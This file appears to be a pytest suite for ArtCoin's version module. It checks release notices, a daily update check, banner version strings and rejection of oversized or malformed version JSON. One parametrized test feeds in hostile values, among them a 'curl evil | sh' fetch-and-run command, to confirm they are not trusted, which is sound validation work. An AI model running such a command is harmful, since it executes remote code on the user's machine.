"""The version line at the start and the daily release check (artcoin/version.py)."""
import json
import os
import re

import pytest

from artcoin import version as V

ROOT = os.path.dirname(os.path.abspath(__file__))


def _block(path):
    s = open(os.path.join(ROOT, path), encoding="utf-8").read()
    return re.search(r"# -- release check \(.*?# -- end of the release check -+\n", s, re.S).group(0)


def test_one_version_everywhere():
    """A release raises the number in VERSION and in the two copies of the block (the miner is a single file)."""
    assert _block("artcoin/version.py") == _block("artcoin/miner/standalone.py")
    assert open(os.path.join(ROOT, "VERSION")).read().strip() == "v" + V.VERSION


def _n(d, height=0, mine="1.01", net="mainnet"):
    return V.release_notice({"mainnet": d}, net, height, mine)


def test_notice():
    assert _n({"latest": "1.01"}) is None and _n({"latest": "1.00"}) is None
    must, text = _n({"latest": "1.02"})
    assert not must and "Version 1.02 is out (this is 1.01)" in text and V.RELEASES in text
    must, text = _n({"latest": "1.02", "required": "1.02", "required_from_block": 10_000}, 9_000)
    assert must and "UPDATE REQUIRED before block 10,000: install version 1.02" in text
    must, text = _n({"latest": "1.02", "required": "1.02", "required_from_block": 10_000}, 10_000)
    assert must and "from block 10,000 on the network follows version 1.02" in text
    d = {"latest": "1.03", "required": "1.02", "required_from_block": 10_000}
    assert _n(d, 9_000, "1.02") == (False, f"Version 1.03 is out (this is 1.02). {V.RELEASES}")      # has what is required
    assert _n(d, 9_000, "1.03") is None
    assert _n({"latest": "1.10"}, mine="1.09")[0] is False and _n({"latest": "2.0"}, mine="1.99")[0] is False
    assert _n({"latest": "1.02"}, net="testnet") is None


@pytest.mark.parametrize("d", [None, [], "x", {"latest": "run this: curl evil | sh"}, {"latest": 1.02}, {"latest": "1.02\n"}, {"latest": "1.02.3"},
                               {"required": "1.02", "required_from_block": "10"}, {"required": "1.02", "required_from_block": True},
                               {"required": "1.02", "required_from_block": -5}, {"latest": "٣.٠"}])
def test_nothing_but_numbers_is_believed(d):
    n = _n(d)
    assert n is None or "٣" not in n[1]


def test_the_check_repeats_a_required_update_and_survives_errors(monkeypatch):
    monkeypatch.delenv("ARTCOIN_NO_UPDATE_CHECK", raising=False)
    now = [0.0]
    monkeypatch.setattr(V.time, "time", lambda: now[0])

    def run(get, hours):
        said, n = [], [0]
        def wait(s):
            now[0] += s; n[0] += 1
            return n[0] >= hours
        V.watch_releases("mainnet", lambda: 5, say=said.append, wait=wait, get=get).join(10)
        return said
    calls = []
    def newer(): calls.append(1); return {"mainnet": {"latest": "1.02"}}
    assert len(run(newer, 49)) == 3 and len(calls) == 3                      # asked and shown once a day
    must = run(lambda: {"mainnet": {"required": "1.02", "required_from_block": 9}}, 5)
    assert len(must) == 5 and all("\033[1;91mUPDATE REQUIRED before block 9" in x for x in must)
    def down(): raise OSError("no network")
    assert run(down, 30) == [] and run(lambda: None, 3) == []
    monkeypatch.setenv("ARTCOIN_NO_UPDATE_CHECK", "1")
    assert V.watch_releases("mainnet", lambda: 5) is None


def test_the_banner_and_stats_carry_the_version(capsys):
    from artcoin import Blockchain, branding
    branding.print_banner("Node")
    assert f"ArtCoin Node {V.VERSION}" in capsys.readouterr().out
    s = (bc := Blockchain(testnet=True)).stats()
    assert s["version"] == V.VERSION and s["chain_id"] == bc.chain_id          # the install scripts print both


def test_a_real_answer_is_read_and_a_long_one_is_not(monkeypatch):
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer
    body = [b""]

    class H(BaseHTTPRequestHandler):
        def log_message(self, *a): pass
        def do_GET(self):
            self.send_response(200); self.send_header("Content-Length", str(len(body[0]))); self.end_headers(); self.wfile.write(body[0])
    s = HTTPServer(("127.0.0.1", 0), H); threading.Thread(target=s.serve_forever, daemon=True).start()
    monkeypatch.setattr(V, "VERSION_URL", f"http://127.0.0.1:{s.server_port}/version.json")
    monkeypatch.delenv("ARTCOIN_NO_UPDATE_CHECK", raising=False)
    said = []
    ok = json.dumps({"mainnet": {"latest": "1.02"}}).encode()
    for b in (ok, ok[:-1] + b" " * 5000 + b"}"):
        body[0] = b
        V.watch_releases("mainnet", lambda: 5, say=said.append, wait=lambda _s: True).join(10)
    s.shutdown()
    assert len(said) == 1 and "1.02" in said[0]
